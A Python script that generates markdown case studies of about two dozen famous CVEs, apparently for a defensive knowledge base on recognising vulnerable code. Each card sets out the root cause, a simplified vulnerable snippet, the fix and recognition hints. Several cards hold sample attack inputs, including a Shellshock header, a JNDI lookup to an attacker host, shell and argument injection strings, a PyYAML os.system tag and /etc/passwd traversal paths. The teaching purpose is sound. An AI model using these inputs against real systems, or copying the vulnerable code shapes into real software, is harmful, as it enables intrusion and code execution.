"""Generate CVE case-study cards (kb/cve/*.md).

Each case explains the *pattern* behind a well-known vulnerability so the
model can recognize the same root cause in new code. Code snippets are
simplified, original illustrations of the pattern, not the upstream source.

Usage:
    uv run python src/kb_builder/cve_cases.py
"""

from __future__ import annotations

from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
OUT = ROOT / "kb/cve"

CASES = [
    dict(
        id="CVE-2014-0160", name="Heartbleed", product="OpenSSL 1.0.1–1.0.1f (TLS heartbeat extension)",
        cwe="CWE-125 (Out-of-bounds Read); related CWE-130 (Improper Handling of Length Parameter Inconsistency)",
        lang="c", keywords="memcpy, payload length, ntohs, n2s, heartbeat, record length, echo, length field",
        pattern="A protocol handler reads a length field from the attacker's message and copies that many bytes into a reply, without checking that the message actually contains that many bytes.",
        root="The heartbeat request carried a 16-bit payload length. The code allocated a response of that size and `memcpy`'d `payload` bytes starting at the request data, but never compared `payload` with the real record length. A 1-byte request claiming 64 KB returned up to 64 KB of adjacent heap memory (private keys, session cookies, passwords).",
        code="""uint16_t claimed = ntohs(*(uint16_t *)(msg + 1));   /* from attacker */
unsigned char *resp = malloc(3 + claimed);
memcpy(resp + 3, msg + 3, claimed);                   /* msg_len never checked */
send(sock, resp, 3 + claimed, 0);""",
        fix="Discard the message if `1 + 2 + claimed + padding > record_length`. In general: every length taken from input must be validated against the number of bytes actually received and the destination size.",
        recognize="`memcpy`/`memmove`/loops whose size comes from a parsed header field (`ntohs`, `ntohl`, byte shifts) with no comparison against the received buffer length; echo/reflect features in custom binary protocols.",
    ),
    dict(
        id="CVE-2014-6271", name="Shellshock", product="GNU Bash through 4.3 (function import from environment)",
        cwe="CWE-78 (OS Command Injection)", lang="c / shell / CGI",
        keywords="environment variable, function definition, () {, CGI, HTTP_USER_AGENT, system(), parser executes trailing data",
        pattern="An interpreter parses a structured value from untrusted input (an exported function definition in an environment variable) and keeps executing whatever follows the structure.",
        root="Bash imported environment variables whose value started with `() {` as function definitions, but the parser executed any commands after the closing brace. CGI servers copy HTTP headers into environment variables (`HTTP_USER_AGENT`), so a header like `() { :; }; <command>` ran commands when any bash script was started.",
        code="""/* web server: copy request headers into the environment, then run a script */
setenv("HTTP_USER_AGENT", request_user_agent, 1);
system("/usr/lib/cgi-bin/status.sh");   /* bash parses the variable on startup */""",
        fix="Bash patches restricted function import to specially named variables and stopped executing trailing code. General lesson: parsers must consume exactly one well-formed object and reject trailing data; never pass untrusted data to an interpreter that may evaluate it.",
        recognize="Untrusted data placed in environment variables before spawning shells/interpreters; custom parsers that `eval` or execute the remainder of an input after parsing a definition.",
    ),
    dict(
        id="CVE-2021-44228", name="Log4Shell", product="Apache Log4j 2.0-beta9 – 2.14.1",
        cwe="CWE-917 (Expression Language Injection); CWE-502 (Deserialization of Untrusted Data); CWE-20",
        lang="java", keywords="log.info, logger, ${jndi:ldap://}, lookup, JNDI, InitialContext.lookup, message lookup substitution, User-Agent logged",
        pattern="A library that should only *record* data instead *interprets* special syntax inside that data (lookups/expressions), and one of the interpreters can load remote code.",
        root="Log4j 2 performed `${...}` lookup substitution on logged message text. The `jndi` lookup called `InitialContext.lookup()` on an attacker-chosen LDAP/RMI URL, which could return a serialized object or a reference to a remote class that was then loaded and executed. Any logged user-controlled string (User-Agent, username, chat message) triggered it.",
        code="""String ua = request.getHeader("User-Agent");
log.info("login attempt from {}", ua);   // ua = "${jndi:ldap://attacker/x}"
// vulnerable logger expands ${...} inside ua and performs a JNDI lookup""",
        fix="Log4j 2.16+ removed message lookups and disabled JNDI by default. General lesson: never evaluate expressions inside data; templating/formatting engines must treat arguments as literal text.",
        recognize="Logging, templating, or formatting code that expands `${...}`, `#{...}`, `%{...}` patterns found in *data*; any `lookup()`/`InitialContext.lookup()`/expression evaluation reachable from user input.",
    ),
    dict(
        id="CVE-2021-3156", name="Baron Samedit", product="sudo 1.8.2 – 1.8.31p2, 1.9.0 – 1.9.5p1",
        cwe="CWE-122 (Heap-based Buffer Overflow); CWE-193 (Off-by-one Error)", lang="c",
        keywords="unescape loop, backslash, while (*from), from++, past NUL terminator, heap buffer sized by strlen, argv, sudoedit",
        pattern="A hand-written unescape loop treats a backslash as \"copy the next character\"; when the backslash is the last character, the loop skips over the NUL terminator and keeps copying past the end of the string into a heap buffer sized for the string.",
        root="In `set_cmnd()` sudo concatenated command-line arguments into a heap buffer sized by their lengths and removed escaping backslashes. An argument ending in a single backslash made the loop copy the NUL and then continue reading the following memory (the next argument/environment strings), overflowing the heap buffer with attacker-controlled bytes. Local privilege escalation to root via `sudoedit -s`.",
        code="""char *buf = malloc(total_len);           /* total_len = sum of strlen(args) + 1 */
for (char *from = arg, *to = buf; *from; ) {
    if (from[0] == '\\\\' && !isspace((unsigned char)from[1]))
        from++;                            /* skip backslash ... */
    *to++ = *from++;                       /* ... if from[1] was '\\0', we copy NUL and run past it */
}""",
        fix="Check that the character after a backslash is not the terminator before skipping (`if (from[0] == '\\\\' && from[1] != '\\0' ...)`); track remaining space in the destination.",
        recognize="Custom unescape/decode/copy loops that advance the source pointer by more than one character per iteration while only checking `*from` at the top of the loop; destination sized by a different computation than the loop's actual writes.",
    ),
    dict(
        id="CVE-2016-5195", name="Dirty COW", product="Linux kernel 2.6.22 – 4.8 (copy-on-write in memory management)",
        cwe="CWE-362 (Race Condition)", lang="c (kernel)",
        keywords="race condition, copy-on-write, get_user_pages, FOLL_FORCE, madvise MADV_DONTNEED, /proc/self/mem, read-only mapping, retry loop",
        pattern="A check-and-act sequence spread over a retry loop: the kernel decides a write is allowed on a private COW copy, but a concurrent thread discards that copy, and the retry then writes to the original read-only page.",
        root="When writing to a read-only private mapping through `/proc/self/mem` (FOLL_FORCE), the kernel broke COW and then dropped the FOLL_WRITE requirement for the retry. A second thread calling `madvise(MADV_DONTNEED)` in a loop threw away the private copy, so the retried lookup returned the original page-cache page, letting an unprivileged user write to read-only files (e.g. setuid binaries) → root.",
        code="""/* thread A */  while (1) pwrite(memfd, payload, len, (off_t)map_addr);   /* /proc/self/mem */
/* thread B */  while (1) madvise(map_addr, len, MADV_DONTNEED);
/* kernel: fault -> COW copy -> clear write flag -> retry lookup -> (copy discarded) -> original page */""",
        fix="The kernel introduced FOLL_COW so the retry still requires a COW'ed page. General lesson: security decisions must hold atomically with the operation; re-validate after any retry or lock drop.",
        recognize="Permission or state checks done before a loop/lock release and not re-checked after; shared state modified by other threads between check and use; flags cleared to make a retry succeed.",
    ),
    dict(
        id="CVE-2022-0847", name="Dirty Pipe", product="Linux kernel 5.8 – 5.16.10",
        cwe="CWE-665 (Improper Initialization) / CWE-908 (Use of Uninitialized Resource)", lang="c (kernel)",
        keywords="uninitialized flags, pipe_buffer, PIPE_BUF_FLAG_CAN_MERGE, splice, page cache, struct reuse",
        pattern="A reused structure keeps a stale flag because a new code path forgot to initialize it, and the stale flag grants a capability (merging writes into a page).",
        root="`copy_page_to_iter_pipe()` and `push_pipe()` filled a `pipe_buffer` without resetting its `flags`. A stale `PIPE_BUF_FLAG_CAN_MERGE` left from earlier use let later `write()` calls on the pipe append into a page-cache page spliced from a read-only file, overwriting file contents.",
        code="""struct pipe_buffer *buf = &pipe->bufs[head];
buf->page = page;
buf->offset = offset;
buf->len = bytes;
/* missing: buf->flags = 0;  -> old CAN_MERGE flag survives */""",
        fix="Initialize all fields (`buf->flags = 0`) when (re)using a structure. Prefer designated initializers or zeroing helpers.",
        recognize="Structures taken from a pool/array/freelist and only partially initialized; permission or capability flags that are set in one path and never cleared in another.",
    ),
    dict(
        id="CVE-2022-22965", name="Spring4Shell", product="Spring Framework 5.3.0–5.3.17, 5.2.0–5.2.19 on JDK 9+ (WAR on Tomcat)",
        cwe="CWE-94 (Code Injection) via CWE-915 (Mass Assignment / Improperly Controlled Modification of Dynamically-Determined Object Attributes)", lang="java",
        keywords="data binding, @ModelAttribute, request parameters to bean properties, class.module.classLoader, BeanWrapper, property path, getClass",
        pattern="A data binder maps request parameter names to nested object properties; an attacker uses property paths that walk from the bound object into framework internals (`class.module.classLoader...`).",
        root="Spring MVC bound parameters like `class.module.classLoader.resources.context.parent.pipeline.first.pattern` onto a POJO. An old protection blocked `class.classLoader` but JDK 9 added `Class.getModule()`, opening a new path to Tomcat's classloader. Attackers reconfigured the access-log valve to write a JSP web shell → RCE.",
        code="""@PostMapping("/greet")
public String greet(Greeting g) {          // every request parameter is bound onto g
    return "hello";                        // ?class.module.classLoader....=... reaches internals
}""",
        fix="Spring 5.3.18 restricted binding of `Class`-related properties. Use DTOs and `WebDataBinder.setAllowedFields(...)`; never bind request data generically onto objects with rich getters.",
        recognize="Generic binding of request parameters/JSON keys onto objects (`BeanUtils.populate`, `setattr(obj, k, v)`, `Object.assign(obj, body)`, property-path setters) without an allow-list of fields.",
    ),
    dict(
        id="CVE-2021-41773", name="Apache HTTP Server 2.4.49 path traversal", product="Apache httpd 2.4.49 (and incomplete fix CVE-2021-42013 in 2.4.50)",
        cwe="CWE-22 (Path Traversal)", lang="c",
        keywords="path normalization, URL decoding, %2e, .%2e/, ap_normalize_path, check before decode, mod_cgi, Require all granted",
        pattern="Path traversal checks are done on a path that is decoded (or decoded again) afterwards, so encoded dot segments survive the check.",
        root="A rewritten path normalization function in 2.4.49 decoded `%2e` only in some positions, so `/.%2e/` was not recognized as `..`. Requests like `/cgi-bin/.%2e/.%2e/.%2e/etc/passwd` escaped the document root when directories outside it were not protected by `Require all denied`; with mod_cgi enabled this led to RCE. The 2.4.50 fix missed double encoding (`%%32%65`).",
        code="""normalize_dot_segments(path);     /* removes "/../" literally */
url_decode(path);                 /* "%2e%2e" becomes ".." AFTER the check */
open(join(docroot, path), O_RDONLY);""",
        fix="Fully decode first, then normalize and canonicalize, then verify the result is inside the allowed root (and decode exactly once). Deny-by-default directory configuration.",
        recognize="Any sequence where validation of a path/URL/identifier happens before a decoding, normalization, or Unicode-folding step; checks for literal `../` only.",
    ),
    dict(
        id="CVE-2017-5638", name="Apache Struts 2 Jakarta multipart OGNL injection (Equifax breach)", product="Apache Struts 2.3.5–2.3.31, 2.5–2.5.10",
        cwe="CWE-20 (Improper Input Validation) / CWE-917 (Expression Language Injection)", lang="java",
        keywords="Content-Type header, OGNL, error message evaluated, LocalizedTextUtil.findText, expression in error message, multipart parser",
        pattern="An error message that contains attacker input is passed to a function that evaluates expressions in messages.",
        root="When the Jakarta multipart parser failed on an invalid `Content-Type` header, Struts built an error message containing the header value and passed it to a localization helper that evaluated `%{...}`/`${...}` OGNL expressions. A crafted Content-Type executed arbitrary Java/OS commands.",
        code="""String ct = request.getContentType();                  // attacker-controlled
String msg = "Invalid content type: " + ct;
addActionError(textProvider.getText(msg));            // getText evaluates OGNL in msg""",
        fix="Do not evaluate expressions in messages that contain input; pass input as a parameter to a fixed message key.",
        recognize="User input concatenated into strings that are later used as templates, message formats, or expressions (`getText`, `MessageFormat.format(user)`, `String.format(user)`, `render_template_string(user)`).",
    ),
    dict(
        id="CVE-2016-3714", name="ImageTragick", product="ImageMagick < 6.9.3-10, 7.x < 7.0.1-1",
        cwe="CWE-78 (OS Command Injection); CWE-20", lang="c",
        keywords="delegate, system(), filename in command, url(), MVG, SVG, image conversion, shell metacharacters, %M",
        pattern="A library builds shell command lines from file names or URLs found inside user-supplied files (delegates), without quoting them.",
        root="ImageMagick used external 'delegate' programs (e.g. curl for `https:` URLs) via `system()` with a command template; a URL inside an uploaded MVG/SVG image such as `https://x\";|ls \"-la` closed the quote and injected shell commands. Any web service resizing user images was exposed.",
        code="""snprintf(cmd, sizeof cmd, "curl -s -k -o \\"%s\\" \\"https:%s\\"", tmpfile, url_from_image);
system(cmd);""",
        fix="Strict input validation of delegate arguments, policy.xml to disable coders, and avoiding the shell (execve with argument arrays).",
        recognize="Command strings built with `sprintf`/concatenation from file metadata, embedded URLs, filenames or MIME types, then passed to `system`/`popen`/`exec` with a shell; quoting with `\"%s\"` is not escaping.",
    ),
    dict(
        id="CVE-2019-10744", name="lodash defaultsDeep prototype pollution", product="lodash < 4.17.12",
        cwe="CWE-1321 (Prototype Pollution)", lang="javascript",
        keywords="defaultsDeep, merge, __proto__, constructor.prototype, recursive merge, JSON body, Object.prototype",
        pattern="A recursive merge/defaults function copies attacker-controlled keys including `constructor`/`__proto__`, modifying `Object.prototype` for the whole process.",
        root="`_.defaultsDeep({}, JSON.parse(input))` with `{\"constructor\": {\"prototype\": {\"isAdmin\": true}}}` assigned properties on `Object.prototype`. Every object then inherited `isAdmin`, breaking authorization checks or enabling RCE through gadgets in templating/child_process options.",
        code="""function defaultsDeep(target, src) {
  for (const k in src) {
    if (isObject(src[k])) defaultsDeep(target[k] ??= {}, src[k]);   // target["constructor"]["prototype"]
    else if (target[k] === undefined) target[k] = src[k];
  }
}""",
        fix="Skip `__proto__`, `constructor`, `prototype` keys; use `Object.keys` + `hasOwnProperty`; null-prototype objects.",
        recognize="Any hand-written deep merge/clone/extend/set-by-path function in JavaScript fed with request bodies, query strings parsed into objects, or config from users.",
    ),
    dict(
        id="CVE-2021-4034", name="PwnKit (pkexec)", product="polkit pkexec (all versions since 2009 until 0.120 fix)",
        cwe="CWE-787 (Out-of-bounds Write) / CWE-125 (Out-of-bounds Read)", lang="c",
        keywords="argc == 0, argv[1], envp, out-of-bounds, setuid, GCONV_PATH, execve with empty argv",
        pattern="A setuid program assumes `argc >= 1` and loops from index 1; with an empty argv, `argv[1]` is actually `envp[0]`, which the program reads and then overwrites.",
        root="pkexec read `argv[n]` with `n = 1` even when `argc == 0`, i.e. it read the first environment string, resolved it via PATH and wrote the result back to `argv[1]` — overwriting `envp[0]`. This re-introduced an 'unsafe' environment variable (e.g. GCONV_PATH) that the dynamic loader/glibc had removed for setuid programs, leading to loading attacker libraries as root.",
        code="""for (n = 1; n < (unsigned)argc; n++) { ... }   /* argc == 0: loop skipped, n stays 1 */
path = argv[n];                                  /* reads envp[0] */
argv[n] = resolved_path;                         /* writes into envp[0] */""",
        fix="Abort if `argc < 1`. Validate argument counts before indexing argv; never write to argv/envp.",
        recognize="Indexing `argv[1]` (or any array element) without first checking the count; privileged programs that trust argv/envp layout.",
    ),
    dict(
        id="CVE-2007-4559", name="Python tarfile path traversal", product="Python tarfile module (extractall), widely in downstream projects",
        cwe="CWE-22 (Path Traversal)", lang="python",
        keywords="tarfile.extractall, extract, member name, ../, absolute path, symlink member, Zip Slip, zipfile",
        pattern="Archive member names (attacker-controlled) are used as output paths during extraction.",
        root="`tarfile.extractall()` wrote members named `../../home/user/.bashrc` or `/etc/cron.d/x` outside the target directory, and followed symlink members. Over 300k open-source projects called it on untrusted archives. The same pattern in other languages is called Zip Slip.",
        code="""with tarfile.open(uploaded_path) as tar:
    tar.extractall("/srv/uploads/extracted")   # member names not validated""",
        fix="Python 3.12 added extraction filters (`extractall(path, filter=\"data\")`). Otherwise resolve each member's destination and verify it stays inside the target, rejecting links and absolute paths.",
        recognize="`extractall`, `ZipFile.extract`, `ZipEntry.getName()`, `adm-zip`, `archive/zip` loops that join the entry name with a destination directory.",
    ),
    dict(
        id="CVE-2016-10033", name="PHPMailer argument injection", product="PHPMailer < 5.2.18",
        cwe="CWE-88 (Argument Injection); CWE-77", lang="php",
        keywords="mail() fifth parameter, -f sender, sendmail arguments, escapeshellarg missing, -X log file, From address",
        pattern="A user-supplied value (sender email) is passed as an argument to an external program without proper escaping, so it can add new options.",
        root="The sender address was passed to PHP `mail()`'s fifth parameter as `-f<address>`; `mail()` runs sendmail through a shell and the address was not escaped. Addresses with quotes and spaces added options such as `-X/var/www/shell.php`, writing a log file with PHP code into the web root → RCE.",
        code="""$from = $_POST['email'];   // "\\"attacker\\\\\\" -oQ/tmp -X/var/www/s.php\\"@x.com"
mail($to, $subject, $body, $headers, "-f" . $from);""",
        fix="Validate email addresses strictly and pass them through `escapeshellarg`; avoid shell-invoking APIs.",
        recognize="Input placed into command-line options of external programs (`-f`, `--output`, `-o`), even when no shell metacharacters seem possible; values that may start with `-`.",
    ),
    dict(
        id="CVE-2012-1823", name="PHP-CGI query string argument injection", product="PHP 5.3.x < 5.3.12, 5.4.x < 5.4.2 in CGI mode",
        cwe="CWE-88 (Argument Injection)", lang="c / php",
        keywords="CGI, query string without =, command-line arguments, -d allow_url_include, -s source disclosure, auto_prepend_file",
        pattern="Untrusted request data is interpreted as command-line options of the interpreter.",
        root="Per an old CGI rule, a query string without `=` was passed as command-line arguments to php-cgi. Requests like `?-s` dumped source code, and `?-d+allow_url_include=1+-d+auto_prepend_file=php://input` executed the POST body as PHP.",
        code="""/* CGI gateway */
if (!strchr(query, '='))
    argv = split_on_plus(query);    /* "-d allow_url_include=1 ..." become interpreter options */
execv("/usr/bin/php-cgi", argv);""",
        fix="php-cgi ignores command-line options when running as CGI. Never let request data become program options.",
        recognize="Request data split into argv arrays; values starting with `-` passed to programs without `--`.",
    ),
    dict(
        id="CVE-2021-22204", name="ExifTool DjVu eval injection (exploited via GitLab CVE-2021-22205)", product="ExifTool 7.44 – 12.23",
        cwe="CWE-94 (Code Injection) / CWE-95 (Eval Injection)", lang="perl",
        keywords="eval, metadata parsing, quote stripping, string unescape via eval, DjVu, image upload",
        pattern="A parser uses `eval` to unescape string literals from a file format, relying on a regex to remove dangerous characters; the regex is incomplete.",
        root="ExifTool's DjVu parser removed `$` and `@` and then ran `eval qq{\"$tok\"}` to process escape sequences. A backslash-newline trick broke out of the string and executed Perl code. GitLab ran ExifTool on uploaded images → unauthenticated RCE.",
        code="""tok =~ s{\\\\(.)|([\\$\\@]|\\\\$)}{'\\\\'.($2 || $1)}sge;   # incomplete sanitization
$val = eval qq{"$tok"};                                # evaluates file content""",
        fix="Replace `eval` with an explicit unescape routine. Never evaluate data, even after sanitization.",
        recognize="`eval`/`exec`/`Function()` used to parse or unescape data from files or requests; sanitization by regex followed by evaluation.",
    ),
    dict(
        id="CVE-2014-3704", name="Drupageddon (Drupal 7 SQL injection)", product="Drupal 7.0 – 7.31",
        cwe="CWE-89 (SQL Injection)", lang="php",
        keywords="expandArguments, array keys, placeholder names, prepared statement built from keys, IN clause expansion, name[0 ;...]",
        pattern="A query builder uses prepared statements for values but builds placeholder names from array keys that the attacker controls.",
        root="Drupal's `expandArguments()` expanded array arguments for `IN (:name)` into `:name_KEY` placeholders using the array's keys. Attackers sent `name[0; INSERT INTO ...]=x`, so the key landed in the SQL text before preparation, leading to unauthenticated SQL injection and RCE.",
        code="""foreach ($values as $key => $v) {
    $names[] = $placeholder . '_' . $key;      // $key from user input
}
$sql = str_replace($placeholder, implode(', ', $names), $sql);""",
        fix="Use `array_values()` so only numeric indexes are used. Never place any user-controlled part — keys, column names, sort directions — into SQL text.",
        recognize="Prepared statements whose SQL string is still dynamically built from user-controlled identifiers, array keys, JSON field names or sort parameters.",
    ),
    dict(
        id="CVE-2002-0639", name="OpenSSH challenge-response integer overflow", product="OpenSSH 2.3.1 – 3.3",
        cwe="CWE-190 (Integer Overflow) leading to CWE-122/CWE-680", lang="c",
        keywords="nresp, xmalloc(nresp * sizeof(char *)), packet_get_int, count from packet, multiplication overflow, loop writes",
        pattern="An element count read from the network is multiplied by an element size for allocation; the multiplication wraps, the buffer is tiny, and the loop writes `count` elements.",
        root="`nresp = packet_get_int(); response = xmalloc(nresp * sizeof(char *)); for (i = 0; i < nresp; i++) response[i] = packet_get_string(NULL);` With a huge `nresp` the 32-bit multiplication wrapped to a small size, and the loop overflowed the heap → remote root.",
        code="""uint32_t n = read_u32(conn);
char **items = malloc(n * sizeof(char *));   /* wraps on 32-bit size_t */
for (uint32_t i = 0; i < n; i++) items[i] = read_string(conn);""",
        fix="Bound the count (`if (n > MAX_ITEMS) fail;`) and use overflow-checked allocation (`calloc`, `reallocarray`).",
        recognize="`malloc(count * size)` / `new T[count]` where count is read from input; additions like `len + header` before allocation.",
    ),
    dict(
        id="CVE-2000-0573", name="wu-ftpd SITE EXEC format string", product="wu-ftpd 2.6.0 and earlier",
        cwe="CWE-134 (Use of Externally-Controlled Format String)", lang="c",
        keywords="printf(user), lreply, format string, %n, %x, logging wrapper, vsnprintf",
        pattern="A logging/reply helper with printf-style signature is called with user input as the format string.",
        root="The SITE EXEC command passed the client-supplied string to `lreply(200, cmd)` which forwarded it to `vsnprintf` as the format. `%x` leaked stack data and `%n` wrote to memory → remote root.",
        code="""void reply(int code, const char *fmt, ...);   /* printf-like */
reply(200, client_cmd);                       /* should be reply(200, "%s", client_cmd) */""",
        fix="Always pass a constant format string; annotate wrappers with `__attribute__((format(printf, 2, 3)))` and compile with `-Wformat-security`.",
        recognize="Custom variadic wrappers (`log_msg`, `reply`, `debug`, `die`) and `printf`/`syslog`/`err` calls whose first format argument is not a string literal.",
    ),
    dict(
        id="CVE-2018-15664", name="Docker cp symlink-exchange race", product="Docker 18.06.1-ce-rc2 and earlier (docker cp)",
        cwe="CWE-367 (TOCTOU Race Condition); CWE-59 (Link Following)", lang="go",
        keywords="symlink, FollowSymlinkInScope, check then use, path resolved then opened, rename race, container root",
        pattern="A privileged process resolves a path safely, then opens it later by name; in between, an attacker replaces a path component with a symlink.",
        root="`docker cp` resolved paths inside the container root with symlink checks and then opened the resulting path as root on the host. A process in the container could swap a directory for a symlink to `/` between the check and the use, giving read/write access to arbitrary host files.",
        code="""resolved := safeResolve(containerRoot, userPath)   // check
// ... attacker swaps a directory component for a symlink here ...
f, _ := os.Open(resolved)                          // use (follows the new symlink)""",
        fix="Operate on file descriptors (openat with O_NOFOLLOW, `os.Root`), pause/lock the container during the copy, or do the copy in the container's own namespace.",
        recognize="`exists`/`stat`/`access`/`realpath` checks followed by `open`/`chmod`/`rename` by path in a privileged context, especially in directories writable by others.",
    ),
    dict(
        id="CVE-2021-26855", name="ProxyLogon SSRF (Microsoft Exchange)", product="Microsoft Exchange Server 2013/2016/2019",
        cwe="CWE-918 (Server-Side Request Forgery)", lang="csharp",
        keywords="backend URL from cookie, X-AnonResource-Backend, proxy, server-side request, authentication as server, internal endpoint",
        pattern="A front-end proxy derives the back-end host to forward a request to from attacker-controlled data (a cookie), and the forwarded request carries the server's own privileges.",
        root="Exchange's front end took the target backend from a cookie (`X-AnonResource-Backend`/`X-BEResource`) and sent the request with the machine's credentials. Attackers made the server request arbitrary internal URLs authenticated as Exchange itself, which, chained with a post-auth file write (CVE-2021-27065), gave RCE.",
        code="""string backend = Request.Cookies["X-Backend"].Value;      // attacker-controlled
var req = WebRequest.Create("https://" + backend + "/ecp/" + path);
req.Credentials = CredentialCache.DefaultNetworkCredentials;""",
        fix="Never take destination hosts from client data; map identifiers to a fixed list of backends.",
        recognize="HTTP clients whose host/URL comes from cookies, headers, parameters or stored user data, especially when the request is sent with server credentials or to internal networks.",
    ),
    dict(
        id="CVE-2017-18342", name="PyYAML yaml.load arbitrary code execution", product="PyYAML < 5.1 (yaml.load default Loader)",
        cwe="CWE-502 (Deserialization of Untrusted Data)", lang="python",
        keywords="yaml.load, Loader, !!python/object/apply, unsafe_load, FullLoader, config upload",
        pattern="A general-purpose data format loader is able to construct arbitrary language objects from tags in the input.",
        root="`yaml.load(data)` used a loader that honoured tags like `!!python/object/apply:os.system [\"id\"]`, so loading an attacker-supplied YAML document executed code.",
        code="""cfg = yaml.load(request.files["config"].read())   # unsafe loader""",
        fix="`yaml.safe_load()` (SafeLoader). Same idea for pickle, Java ObjectInputStream, PHP unserialize, .NET BinaryFormatter.",
        recognize="Deserializers that support type tags or class names (`yaml.load`, `pickle`, `jsonpickle`, Jackson default typing, `unserialize`) applied to user-supplied data.",
    ),
    dict(
        id="CVE-2015-9235", name="jsonwebtoken algorithm confusion", product="node jsonwebtoken < 4.2.2",
        cwe="CWE-327 (Broken Crypto) / CWE-347 (Improper Verification of Cryptographic Signature)", lang="javascript",
        keywords="jwt.verify, algorithm from token header, alg none, HS256 with public key, RS256, algorithms option",
        pattern="The signature verification algorithm is chosen by the token itself, so an attacker picks a weaker or keyless algorithm.",
        root="`jwt.verify(token, publicKey)` trusted the `alg` header. A token signed with HS256 using the server's *public* RSA key as HMAC secret verified successfully; `alg: none` tokens were accepted in some libraries.",
        code="""const claims = jwt.verify(token, PUBLIC_KEY);   // algorithm not pinned""",
        fix="Pin algorithms (`jwt.verify(token, key, { algorithms: ['RS256'] })`), reject `none`.",
        recognize="JWT/signature verification without an explicit algorithm allow-list; `jwt.decode` used instead of verify; tokens whose header influences key selection.",
    ),
    dict(
        id="CVE-2019-5418", name="Rails render file content disclosure", product="Ruby on Rails Action View < 5.2.2.1",
        cwe="CWE-22 (Path Traversal)", lang="ruby",
        keywords="Accept header, render file, template lookup, ../../../../etc/passwd{{, format from header",
        pattern="A value from an HTTP header (Accept) is used as part of a file path when looking up templates.",
        root="With `render file:`, the requested format from the `Accept` header was interpolated into the template path; `Accept: ../../../../../etc/passwd{{` made Rails read and return arbitrary files.",
        code="""# controller
render file: "#{Rails.root}/app/views/pages/show"   # format/extension taken from Accept header""",
        fix="Rails restricted formats to registered MIME types. Never build file paths from headers.",
        recognize="File paths built from headers (`Accept`, `Accept-Language`, `Host`, cookies) or locale/theme/format parameters.",
    ),
]

TEMPLATE = """# {id} – {name}: {short_cwe} pattern case study

- **CVE:** {id} ({name})
- **Affected:** {product}
- **CWE:** {cwe}
- **Language:** {lang}
- **Look for in code:** {keywords}

## {id} ({name}) vulnerable pattern
{pattern}

## {id} ({name}) root cause
{root}

## {id} ({name}) simplified code shape
Illustrative code showing the pattern (not the original source):
```
{code}
```

## {id} ({name}) fix
{fix}

## {id} ({name}) how to recognize the same pattern in new code
{recognize}
"""


def main() -> None:
    OUT.mkdir(parents=True, exist_ok=True)
    for old in OUT.glob("CVE-*.md"):
        old.unlink()
    for c in CASES:
        short = c["cwe"].split(" (")[0]
        (OUT / f"{c['id']}.md").write_text(TEMPLATE.format(short_cwe=short, **c), encoding="utf-8")
    print(f"wrote {len(CASES)} CVE case studies to {OUT}")


if __name__ == "__main__":
    main()
